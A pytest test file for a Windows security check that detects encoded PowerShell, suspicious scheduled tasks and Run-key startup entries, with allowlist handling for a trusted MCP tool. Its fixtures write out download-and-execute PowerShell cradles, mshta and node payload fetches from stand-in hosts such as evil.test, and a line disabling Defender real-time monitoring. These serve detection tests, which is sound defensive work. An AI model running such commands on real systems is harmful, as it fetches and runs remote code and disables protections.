"""
Tests for checks/check_suspicious_processes.py - encoded PowerShell detection (without
wmic, which current Windows 11 builds no longer ship), scheduled-task and Run-key rules.
All schtasks / reg / PowerShell calls are stubbed.
"""

import types

import pytest
from tests.support import load_check


sp = load_check("suspicious_processes")


@pytest.fixture(autouse=True)
def nothing_signed(monkeypatch):
    """The book of signatures of the PC that runs the tests is never read."""
    monkeypatch.setattr(sp, "_signed_tasks", lambda: {})


CONFIG = {"checks": {"suspicious_processes": {"enabled": True, "severity": "HIGH"}}}
B64 = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA"


def _b64(text):
    import base64
    return base64.b64encode(text.encode("utf-16-le")).decode()


WRAPPER = _b64("$OutputEncoding = [System.Text.Encoding]::UTF8; [Console]::OutputEncoding = [System.Text.Encoding]::UTF8; Get-Date")


class TestClassify:
    @pytest.mark.parametrize("payload", [
        "IEX (New-Object Net.WebClient).DownloadString('http://x.test/a')",
        "iwr http://x.test/a.ps1 | iex",
        "powershell -w hidden -c calc",
        "[System.Convert]::FromBase64String('AAAA')",
        "Set-MpPreference -DisableRealtimeMonitoring 1; amsi bypass",
    ])
    def test_suspicious_payloads(self, payload):
        suspicious, preview = sp.classify_encoded_command(f"powershell -enc {_b64(payload)}")
        assert suspicious and preview

    @pytest.mark.parametrize("payload", [
        "$OutputEncoding = [System.Text.Encoding]::UTF8; Get-Date",
        "Get-ChildItem C:\\Temp | Measure-Object",
    ])
    def test_benign_payloads(self, payload):
        suspicious, _ = sp.classify_encoded_command(f"powershell -enc {_b64(payload)}")
        assert not suspicious

    def test_decode_roundtrip_and_none(self):
        assert sp.decode_encoded_command(f"pwsh -e {_b64('Get-Date' + ' ' * 20)}").startswith("Get-Date")
        assert sp.decode_encoded_command("powershell -File a.ps1") is None

    def test_preview_is_truncated_and_single_line(self):
        payload = "line1\nline2 " + "x" * 300
        _, preview = sp.classify_encoded_command("powershell -enc " + _b64(payload))
        assert len(preview) <= 90 and "\n" not in preview


class Out:
    def __init__(self, stdout="", returncode=0, stderr=""):
        self.stdout, self.returncode, self.stderr = stdout, returncode, stderr


class TestEncodedPattern:
    @pytest.mark.parametrize("cmd", [
        f"powershell.exe -NoProfile -enc {B64}",
        f"powershell.exe -EncodedCommand {B64}",
        f"powershell.exe -e {B64}",
        f"powershell.exe -ec {B64}",
        f"pwsh -nop -w hidden -encodedcommand {B64}",
        f'powershell -enc "{B64}"',
    ])
    def test_detects_encoded_payloads(self, cmd):
        assert sp.find_encoded_commands([cmd]) == [cmd]

    @pytest.mark.parametrize("cmd", [
        "powershell.exe -NoProfile -Command Get-Process",
        "powershell.exe -File C:\\scripts\\backup.ps1",
        "powershell -Command Get-Content x.txt -Encoding UTF8",
        "powershell -enc short",
        "powershell -ExecutionPolicy Bypass -File run.ps1",
        "",
    ])
    def test_ignores_normal_commands(self, cmd):
        assert sp.find_encoded_commands([cmd]) == []

    def test_filters_only_the_bad_lines(self):
        good, bad = "powershell -File a.ps1", f"powershell -enc {B64}"
        assert sp.find_encoded_commands([good, bad, good]) == [bad]


class TestCommandLines:
    def test_uses_cim_not_wmic(self, monkeypatch):
        seen = {}

        def fake(cmd, **kw):
            seen["cmd"] = cmd
            return Out("powershell.exe -File a.ps1\n\npwsh -c x\n")

        monkeypatch.setattr("process_utils.run_program", fake)
        assert sp.get_powershell_command_lines() == ["powershell.exe -File a.ps1", "pwsh -c x"]
        assert "wmic" not in " ".join(seen["cmd"]).lower()
        assert "Get-CimInstance" in " ".join(seen["cmd"])

    def test_nonzero_exit_raises(self, monkeypatch):
        monkeypatch.setattr("process_utils.run_program", lambda *a, **k: Out("", 1, "access denied"))
        with pytest.raises(RuntimeError):
            sp.get_powershell_command_lines()


class TestEncodedPowershellCheck:
    def test_reports_suspicious_encoded_process_with_decoded_text(self, monkeypatch):
        monkeypatch.setattr(sp, "get_powershell_command_lines", lambda: [f"powershell -enc {B64}"])
        issues, details = sp.check_encoded_powershell()
        assert len(issues) == 1 and "Suspicious encoded PowerShell" in issues[0]
        assert "IEX" in issues[0] and details == []

    def test_benign_tool_wrapper_is_a_detail_not_an_issue(self, monkeypatch):
        monkeypatch.setattr(sp, "get_powershell_command_lines", lambda: [f"pwsh -NoProfile -EncodedCommand {WRAPPER}"])
        issues, details = sp.check_encoded_powershell()
        assert issues == [] and any("benign-looking" in d and "OutputEncoding" in d for d in details)

    def test_undecodable_payload_is_suspicious(self, monkeypatch):
        junk = "A" * 3 + "!" + "B" * 30  # not valid base64 once the pattern stops at '!'
        monkeypatch.setattr(sp, "get_powershell_command_lines", lambda: [f"powershell -enc {junk}"])
        monkeypatch.setattr(sp, "find_encoded_commands", lambda lines: list(lines))
        issues, _ = sp.check_encoded_powershell()
        assert issues and "could not decode" in issues[0]

    def test_clean_machine(self, monkeypatch):
        monkeypatch.setattr(sp, "get_powershell_command_lines", lambda: ["powershell -File a.ps1"])
        assert sp.check_encoded_powershell() == ([], [])

    def test_tool_failure_is_a_detail_not_a_crash(self, monkeypatch):
        def boom():
            raise OSError("no powershell")

        monkeypatch.setattr(sp, "get_powershell_command_lines", boom)
        issues, details = sp.check_encoded_powershell()
        assert issues == [] and "PowerShell check error" in details[0]


SCHTASKS = """
TaskName:                             {name}
Task To Run:                          {cmd}
"""


class TestScheduledTasks:
    def _run(self, monkeypatch, name, cmd):
        monkeypatch.setattr("process_utils.run_program", lambda *a, **k: Out(SCHTASKS.format(name=name, cmd=cmd)))
        return sp.check_scheduled_tasks()

    @pytest.mark.parametrize("cmd", [
        f"powershell.exe -enc {B64}",
        "powershell.exe -w hidden -File x.ps1",
        "cmd.exe /c curl http://x.test/a.exe",
        "node http://evil.test/payload.js",
        "python -c import socket",
        "wscript C:\\x.vbs",
        "mshta http://x.test/a.hta",
    ])
    def test_risky_commands_from_unknown_owner_flagged(self, monkeypatch, cmd):
        issues, _ = self._run(monkeypatch, "\\Updater", cmd)
        assert len(issues) == 1 and "\\Updater" in issues[0]

    def test_a_well_known_name_is_no_excuse(self, monkeypatch):
        """Everybody can give a task any name, so a word such as Google or System in it proves nothing."""
        issues, _ = self._run(monkeypatch, "\\GoogleSystemUpdate", "powershell -w hidden -File m.ps1")
        assert len(issues) == 1 and "GoogleSystemUpdate" in issues[0]

    def test_benign_task_not_flagged(self, monkeypatch):
        issues, _ = self._run(monkeypatch, "\\Backup", "C:\\Tools\\backup.exe --nightly")
        assert issues == []

    ALLOW = [{"name_prefix": "\\ClaudeMCP", "command_contains": "C:\\TNY\\Scripts\\"}]
    HIDDEN = 'powershell.exe -NonInteractive -WindowStyle Hidden -File "C:\\TNY\\Scripts\\restore.ps1"'

    def test_allowlisted_task_not_flagged(self, monkeypatch):
        monkeypatch.setattr("process_utils.run_program", lambda *a, **k: Out(SCHTASKS.format(name="\\ClaudeMCPRestore", cmd=self.HIDDEN)))
        issues, details = sp.check_scheduled_tasks(self.ALLOW)
        assert issues == [] and any("Allowed scheduled task" in d for d in details)

    def test_allowlist_needs_matching_command_path(self, monkeypatch):
        evil = 'powershell.exe -WindowStyle Hidden -File "C:\\Users\\Public\\x.ps1"'
        monkeypatch.setattr("process_utils.run_program", lambda *a, **k: Out(SCHTASKS.format(name="\\ClaudeMCPRestore", cmd=evil)))
        issues, _ = sp.check_scheduled_tasks(self.ALLOW)
        assert len(issues) == 1

    def test_allowlist_needs_matching_name(self, monkeypatch):
        monkeypatch.setattr("process_utils.run_program", lambda *a, **k: Out(SCHTASKS.format(name="\\Other", cmd=self.HIDDEN)))
        assert len(sp.check_scheduled_tasks(self.ALLOW)[0]) == 1

    @pytest.mark.parametrize("entry", [{"name_prefix": "\\ClaudeMCP"}, {"command_contains": "C:\\TNY\\"}, {}, "str", None])
    def test_incomplete_allow_entries_never_match(self, entry):
        assert not sp.is_allowed_task("\\ClaudeMCPRestore", self.HIDDEN, [entry])

    def test_run_passes_config_allowlist_through(self, monkeypatch):
        monkeypatch.setattr("process_utils.run_program", lambda cmd, **k: Out(
            SCHTASKS.format(name="\\ClaudeMCPRestore", cmd=self.HIDDEN) if cmd[0] == "schtasks" else ""))
        monkeypatch.setattr(sp, "get_powershell_command_lines", lambda: [])
        cfg = {"checks": {"suspicious_processes": {"severity": "HIGH", "allowed_tasks": self.ALLOW}}}
        assert sp.run(cfg).status == "PASS"
        assert sp.run(CONFIG).status == "FAIL"

    def test_schtasks_failure_is_a_detail(self, monkeypatch):
        def boom(*a, **k):
            raise OSError("denied")

        monkeypatch.setattr("process_utils.run_program", boom)
        issues, details = sp.check_scheduled_tasks()
        assert issues == [] and "Scheduled task check error" in details[0]


class TestRunKeys:
    def _run(self, monkeypatch, line):
        monkeypatch.setattr("process_utils.run_program", lambda *a, **k: Out(f"HKEY\\Run\n    {line}\n"))
        return sp.check_registry_run_keys()

    @pytest.mark.parametrize("line", [
        "Updater    REG_SZ    node C:\\x\\agent.js",
        "Helper    REG_SZ    python C:\\x\\a.py",
        "Bridge    REG_SZ    npx some-mcp-server",
        "Svc    REG_SZ    uvx something",
        f"Loader    REG_SZ    powershell -enc {B64}",
    ])
    def test_ai_related_startup_entries_flagged(self, monkeypatch, line):
        issues, _ = self._run(monkeypatch, line)
        assert issues  # once per scanned key

    def test_ollama_startup_is_expected(self, monkeypatch):
        issues, details = self._run(monkeypatch, "Ollama    REG_SZ    C:\\Users\\x\\ollama app.exe")
        assert issues == [] and any("expected" in d for d in details)

    def test_ordinary_entry_is_a_detail(self, monkeypatch):
        issues, details = self._run(monkeypatch, "OneDrive    REG_SZ    C:\\OneDrive\\OneDrive.exe")
        assert issues == [] and any("Run key entry" in d for d in details)

    def test_non_value_lines_ignored(self, monkeypatch):
        monkeypatch.setattr("process_utils.run_program", lambda *a, **k: Out("HKEY_CURRENT_USER\\Run\n\n"))
        assert sp.check_registry_run_keys() == ([], [])


class TestRun:
    def _stub(self, monkeypatch, tasks=(), keys=(), enc=()):
        monkeypatch.setattr(sp, "check_scheduled_tasks", lambda allowed=(): (list(tasks), []))
        monkeypatch.setattr(sp, "check_registry_run_keys", lambda: (list(keys), []))
        monkeypatch.setattr(sp, "check_encoded_powershell", lambda *a: (list(enc), []))

    def test_clean_passes(self, monkeypatch):
        self._stub(monkeypatch)
        assert sp.run(CONFIG).status == "PASS"

    @pytest.mark.parametrize("where", ["tasks", "keys", "enc"])
    def test_any_indicator_fails(self, monkeypatch, where):
        self._stub(monkeypatch, **{where: ["bad thing"]})
        r = sp.run(CONFIG)
        assert r.status == "FAIL" and r.remediation and "bad thing" in "\n".join(r.details)

    def test_indicators_are_summed(self, monkeypatch):
        self._stub(monkeypatch, tasks=["a"], keys=["b"], enc=["c"])
        assert "3 suspicious" in sp.run(CONFIG).message


class TestStaleAllowlistEntries:
    ALLOW = [{"name_prefix": "\\UDCExport", "command_contains": "C:\\Scripts\\export.ps1"}]
    CMD = 'powershell.exe -WindowStyle Hidden -File "C:\\Scripts\\export.ps1"'

    def _tasks(self, monkeypatch, name, cmd):
        monkeypatch.setattr("process_utils.run_program", lambda c, **k: Out(
            SCHTASKS.format(name=name, cmd=cmd) if c[0] == "schtasks" else ""))
        monkeypatch.setattr(sp, "get_powershell_command_lines", lambda: [])

    def _cfg(self):
        return {"checks": {"suspicious_processes": {"severity": "HIGH", "allowed_tasks": self.ALLOW}}}

    def test_entry_with_a_matching_task_is_not_stale(self, monkeypatch):
        self._tasks(monkeypatch, "\\UDCExport", self.CMD)
        _, details = sp.check_scheduled_tasks(self.ALLOW)
        assert not any(d.startswith(sp.STALE_PREFIX) for d in details)

    def test_entry_is_not_stale_when_the_task_is_no_longer_risky(self, monkeypatch):
        self._tasks(monkeypatch, "\\UDCExport", "powershell.exe -File C:\\Scripts\\export.ps1")
        _, details = sp.check_scheduled_tasks(self.ALLOW)
        assert not any(d.startswith(sp.STALE_PREFIX) for d in details)

    def test_entry_with_no_matching_task_is_reported_stale(self, monkeypatch):
        self._tasks(monkeypatch, "\\Backup", "C:\\Tools\\backup.exe")
        issues, details = sp.check_scheduled_tasks(self.ALLOW)
        assert issues == []
        assert [d for d in details if d.startswith(sp.STALE_PREFIX)]

    def test_same_name_but_different_script_counts_as_stale(self, monkeypatch):
        self._tasks(monkeypatch, "\\UDCExport", 'powershell.exe -File "C:\\Other\\x.ps1"')
        _, details = sp.check_scheduled_tasks(self.ALLOW)
        assert [d for d in details if d.startswith(sp.STALE_PREFIX)]

    def test_empty_task_list_is_not_treated_as_stale(self, monkeypatch):
        monkeypatch.setattr("process_utils.run_program", lambda *a, **k: Out(""))
        _, details = sp.check_scheduled_tasks(self.ALLOW)
        assert not any(d.startswith(sp.STALE_PREFIX) for d in details)

    def test_run_warns_when_only_stale_entries_exist(self, monkeypatch):
        self._tasks(monkeypatch, "\\Backup", "C:\\Tools\\backup.exe")
        result = sp.run(self._cfg())
        assert result.status == "WARN" and "no longer match" in result.message
        assert "config.json" in result.remediation

    def test_run_passes_when_the_entry_matches_a_task(self, monkeypatch):
        self._tasks(monkeypatch, "\\UDCExport", self.CMD)
        assert sp.run(self._cfg()).status == "PASS"

    def test_real_issues_still_fail_even_with_a_stale_entry(self, monkeypatch):
        self._tasks(monkeypatch, "\\Updater", "wscript C:\\x.vbs")
        assert sp.run(self._cfg()).status == "FAIL"


# ---- accepted tool: an encoded command from it whose only red flag is a web address is a WARN-RISK, shown in full ----------------------
WRAPPER_PREAMBLE = "$OutputEncoding = [System.Text.Encoding]::UTF8; [Console]::OutputEncoding = [System.Text.Encoding]::UTF8"
TRUSTED = [{"parent": "python.exe -m windows_mcp", "starts_with": WRAPPER_PREAMBLE}]
MCP_PARENT = "parent=python.exe -m windows_mcp"
URL_COMMAND = WRAPPER_PREAMBLE + "; $r = Invoke-RestMethod -Uri 'https://api.example.test/runs?per_page=4'; $r.items | ForEach-Object { $_.name }"


def _line(command, parent=MCP_PARENT):
    return f"{parent}\tpwsh -NoProfile -EncodedCommand {_b64(command)}"


class TestClassifyShowsWhatMatched:
    def test_a_match_beyond_the_preview_is_named(self):
        suspicious, preview = sp.classify_encoded_command("powershell -enc " + _b64(WRAPPER_PREAMBLE + "; Get-Item https://api.example.test/x"))
        assert suspicious and "[matched: https://api.example.test/x" in preview

    def test_hard_and_url_patterns_are_separate_and_together_the_old_pattern(self):
        assert sp.HARD_PAYLOAD.search("x iex y") and not sp.HARD_PAYLOAD.search("see https://a.test")
        assert sp.URL_PAYLOAD.search("see https://a.test") and sp.SUSPICIOUS_PAYLOAD.search("see https://a.test") and sp.SUSPICIOUS_PAYLOAD.search("iex")


class TestTrustedEntry:
    def test_both_parent_and_start_must_match(self):
        ok = sp.trusted_entry_for("python.exe -m windows_mcp", URL_COMMAND, TRUSTED)
        assert ok is TRUSTED[0]
        assert sp.trusted_entry_for("PYTHON.EXE -M WINDOWS_MCP", "  " + URL_COMMAND, TRUSTED) is TRUSTED[0]          # case and leading space
        assert sp.trusted_entry_for("python.exe -m other_tool", URL_COMMAND, TRUSTED) is None                            # another parent
        assert sp.trusted_entry_for("python.exe -m windows_mcp_evil", URL_COMMAND, TRUSTED) is None                      # lookalike parent
        assert sp.trusted_entry_for("python.exe -m windows_mcp", "iwr https://a.test | iex", TRUSTED) is None            # does not start like the tool
        assert sp.trusted_entry_for("python.exe -m windows_mcp", None, TRUSTED) is None
        assert sp.trusted_entry_for("python.exe -m windows_mcp", URL_COMMAND, []) is None

    @pytest.mark.parametrize("bad", [None, "text", 5, {}, {"parent": "python.exe -m windows_mcp"}, {"starts_with": "x"}, {"parent": "", "starts_with": ""}])
    def test_bad_or_incomplete_entries_accept_nothing(self, bad):
        assert sp.trusted_entry_for("python.exe -m windows_mcp", URL_COMMAND, [bad]) is None


class TestAcceptedToolCheck:
    def test_web_address_alone_from_the_accepted_tool_is_a_risk_detail_with_the_full_text(self, monkeypatch):
        monkeypatch.setattr(sp, "get_powershell_command_lines", lambda: [_line(URL_COMMAND)])
        issues, details = sp.check_encoded_powershell(TRUSTED)
        assert issues == [] and len(details) == 1 and details[0].startswith(sp.RISK_PREFIX)
        assert "https://api.example.test/runs?per_page=4" in details[0] and "ForEach-Object" in details[0] and "python.exe -m windows_mcp" in details[0]

    def test_without_the_config_entry_the_same_command_is_still_an_issue(self, monkeypatch):
        monkeypatch.setattr(sp, "get_powershell_command_lines", lambda: [_line(URL_COMMAND)])
        issues, details = sp.check_encoded_powershell()
        assert len(issues) == 1 and "[matched: https://api.example.test" in issues[0] and details == []

    def test_another_parent_with_the_same_text_is_an_issue(self, monkeypatch):
        monkeypatch.setattr(sp, "get_powershell_command_lines", lambda: [_line(URL_COMMAND, "parent=python.exe -m something_else")])
        issues, _ = sp.check_encoded_powershell(TRUSTED)
        assert len(issues) == 1

    @pytest.mark.parametrize("cradle", ["iwr https://a.test/x.ps1 | iex", "(New-Object Net.WebClient).DownloadString('https://a.test')",
                                       "powershell -w hidden -c calc", "curl https://a.test", "[Convert]::FromBase64String('AA')"])
    def test_a_real_cradle_from_the_accepted_tool_still_fails(self, monkeypatch, cradle):
        monkeypatch.setattr(sp, "get_powershell_command_lines", lambda: [_line(WRAPPER_PREAMBLE + "; " + cradle)])
        issues, details = sp.check_encoded_powershell(TRUSTED)
        assert len(issues) == 1 and details == []

    def test_the_tool_without_a_web_address_stays_a_plain_benign_detail(self, monkeypatch):
        monkeypatch.setattr(sp, "get_powershell_command_lines", lambda: [_line(WRAPPER_PREAMBLE + "; Get-Date")])
        issues, details = sp.check_encoded_powershell(TRUSTED)
        assert issues == [] and len(details) == 1 and "benign-looking" in details[0] and not details[0].startswith(sp.RISK_PREFIX)

    def test_a_very_long_command_is_cut_at_2000_characters(self, monkeypatch):
        monkeypatch.setattr(sp, "get_powershell_command_lines", lambda: [_line(URL_COMMAND + " # " + "x" * 5000)])
        _, details = sp.check_encoded_powershell(TRUSTED)
        assert len(details[0]) < 2300


class TestRunWithAcceptedTool:
    CFG = {"checks": {"suspicious_processes": {"severity": "HIGH", "trusted_encoded_parents": TRUSTED}}}

    def test_an_accepted_tool_command_makes_the_check_a_warn_risk(self, monkeypatch):
        monkeypatch.setattr(sp, "check_scheduled_tasks", lambda allowed=(): ([], []))
        monkeypatch.setattr(sp, "check_registry_run_keys", lambda: ([], []))
        monkeypatch.setattr(sp, "get_powershell_command_lines", lambda: [_line(URL_COMMAND)])
        r = sp.run(self.CFG)
        assert r.status == "WARN-RISK" and "accepted tool" in r.message and r.remediation and any(d.startswith(sp.RISK_PREFIX) for d in r.details)

    def test_any_other_issue_still_fails_even_with_an_accepted_tool_command(self, monkeypatch):
        monkeypatch.setattr(sp, "check_scheduled_tasks", lambda allowed=(): (["bad task"], []))
        monkeypatch.setattr(sp, "check_registry_run_keys", lambda: ([], []))
        monkeypatch.setattr(sp, "get_powershell_command_lines", lambda: [_line(URL_COMMAND)])
        r = sp.run(self.CFG)
        assert r.status == "FAIL" and any(d.startswith(sp.RISK_PREFIX) for d in r.details)

    def test_without_the_config_entry_the_check_fails_as_before(self, monkeypatch):
        monkeypatch.setattr(sp, "check_scheduled_tasks", lambda allowed=(): ([], []))
        monkeypatch.setattr(sp, "check_registry_run_keys", lambda: ([], []))
        monkeypatch.setattr(sp, "get_powershell_command_lines", lambda: [_line(URL_COMMAND)])
        assert sp.run(CONFIG).status == "FAIL"


class TestStartupEntriesAndTasks:
    @pytest.mark.parametrize("value, expected", [
        ('"C:\\Users\\x\\Programs\\Ollama\\ollama app.exe" /min', True), ("C:\\x\\Ollama.exe serve", True), ("node C:\\x\\ollama.js", False), (f"powershell -enc {B64} ollama", False), ("C:\\x\\claude.exe --note ollama.exe", False)])
    def test_only_ollama_itself_is_expected(self, monkeypatch, value, expected):
        """Its name anywhere in the line was enough once, so a command could carry it as a password."""
        monkeypatch.setattr("process_utils.run_program", lambda *a, **k: types.SimpleNamespace(returncode=0, stdout=f"    Tool    REG_SZ    {value}\n", stderr=""))
        issues, details = sp.check_registry_run_keys()
        assert bool(issues) is not expected and any("Ollama in startup" in d for d in details) is expected

    def test_an_entry_is_told_once_for_each_key(self, monkeypatch):
        monkeypatch.setattr("process_utils.run_program", lambda *a, **k: types.SimpleNamespace(returncode=0, stdout="    Tool    REG_SZ    npx claude node\n    (Default)\n", stderr=""))
        issues, _details = sp.check_registry_run_keys()
        assert len(issues) == 3 and len(set(issues)) == 3

    def test_what_cannot_be_asked_is_never_a_pass(self, monkeypatch):
        missed = []
        monkeypatch.setattr(sp, "could_not_look", missed.append)
        monkeypatch.setattr("process_utils.run_program", lambda *a, **k: (_ for _ in ()).throw(OSError("no")))
        assert any("Registry check error" in d for d in sp.check_registry_run_keys()[1]) and any("Scheduled task check error" in d for d in sp.check_scheduled_tasks()[1]) and any("PowerShell check error" in d for d in sp.check_encoded_powershell()[1])
        assert {"the scheduled tasks", "the running PowerShell commands", "the programs that start with Windows (registry)"} <= set(missed)

    def test_the_list_of_tasks(self, monkeypatch):
        text = "Task To Run:    lost.exe\nTaskName:   \\One\nNext Run Time: x\nTask To Run:   a.exe: b\nTask To Run:\nTaskName: \\Two\nTask To Run: b.exe\nTaskName: \\Two\nTask To Run: b.exe\n"
        monkeypatch.setattr("process_utils.run_program", lambda *a, **k: types.SimpleNamespace(returncode=0, stdout=text, stderr=""))
        assert sp._tasks() == [("\\One", "a.exe: b"), ("\\Two", "b.exe")]

    def test_a_payload_keeps_its_number_whatever_starts_it(self):
        one, same, other = f"powershell -enc {B64}", f"pwsh.exe -NoProfile -EncodedCommand {B64}", f"powershell -enc {WRAPPER}"
        assert sp._payload_id(one) == sp._payload_id(same) != sp._payload_id(other) and len(sp._payload_id(one)) == 8


class TestAChatThatYouSignedFor:
    """A tool that works in the background hides its window. From a chat that you signed for, that alone is no alarm."""
    SAID = "# who: My chat | why: runs the tests\n"

    @pytest.fixture
    def signed(self, monkeypatch):
        from datetime import datetime, timedelta
        now, days = datetime.now().astimezone(), timedelta(days=1)
        permits = {"My chat": [sp.chat_permits.Permit("My chat", ("C:\\Work\\Demo",), (), "", now - days, now + days)], "Old chat": [sp.chat_permits.Permit("Old chat", ("C:\\Work\\Demo",), (), "", now - 2 * days, now - days)]}
        monkeypatch.setattr(sp.chat_permits.Chats, "permits", lambda self: permits)

    def look(self, monkeypatch, text, parent="parent=python.exe -m windows_mcp\t"):
        monkeypatch.setattr(sp, "get_powershell_command_lines", lambda: [f"{parent}powershell -EncodedCommand {_b64(text)}"])
        return sp.check_encoded_powershell()

    def test_only_a_hidden_window_is_known(self, monkeypatch, signed):
        issues, details = self.look(monkeypatch, self.SAID + "$p = Start-Process python -WindowStyle Hidden -PassThru; $p.WaitForExit(100)")
        assert issues == [] and details == ["Encoded PowerShell from My chat, a chat that you signed for: it only starts a program without a window"]

    @pytest.mark.parametrize("text", ["iwr https://x/a.ps1 | iex", "Start-Process python -WindowStyle Hidden; iex $x", "powershell -w hidden -ExecutionPolicy Bypass", "Start-Process x -WindowStyle Hidden; curl http://x"])
    def test_anything_more_is_reported_all_the_same(self, monkeypatch, signed, text):
        assert len(self.look(monkeypatch, self.SAID + text)[0]) == 1

    def test_with_the_switch_off_it_is_reported(self, monkeypatch, signed):
        monkeypatch.setattr(sp, "get_powershell_command_lines", lambda: [f"parent=python.exe -m windows_mcp\tpowershell -EncodedCommand {_b64(self.SAID + 'Start-Process python -WindowStyle Hidden')}"])
        monkeypatch.setattr(sp, "check_scheduled_tasks", lambda *a: ([], []))
        monkeypatch.setattr(sp, "check_registry_run_keys", lambda: ([], []))
        assert sp.run(CONFIG).status == "PASS" and sp.run({"checks": {"command_approvals": {"recognize_signed_chats": False}}}).status == "FAIL"

    @pytest.mark.parametrize("who", ["", "# who: Old chat | why: x\n", "# who: Nobody | why: x\n"])
    def test_without_a_permission_that_counts_now_it_is_reported(self, monkeypatch, signed, who):
        assert len(self.look(monkeypatch, who + "Start-Process python -WindowStyle Hidden")[0]) == 1

    def test_a_command_that_does_not_say_what_started_it_is_reported(self, monkeypatch, signed):
        assert len(self.look(monkeypatch, self.SAID + "Start-Process python -WindowStyle Hidden", parent="")[0]) == 1
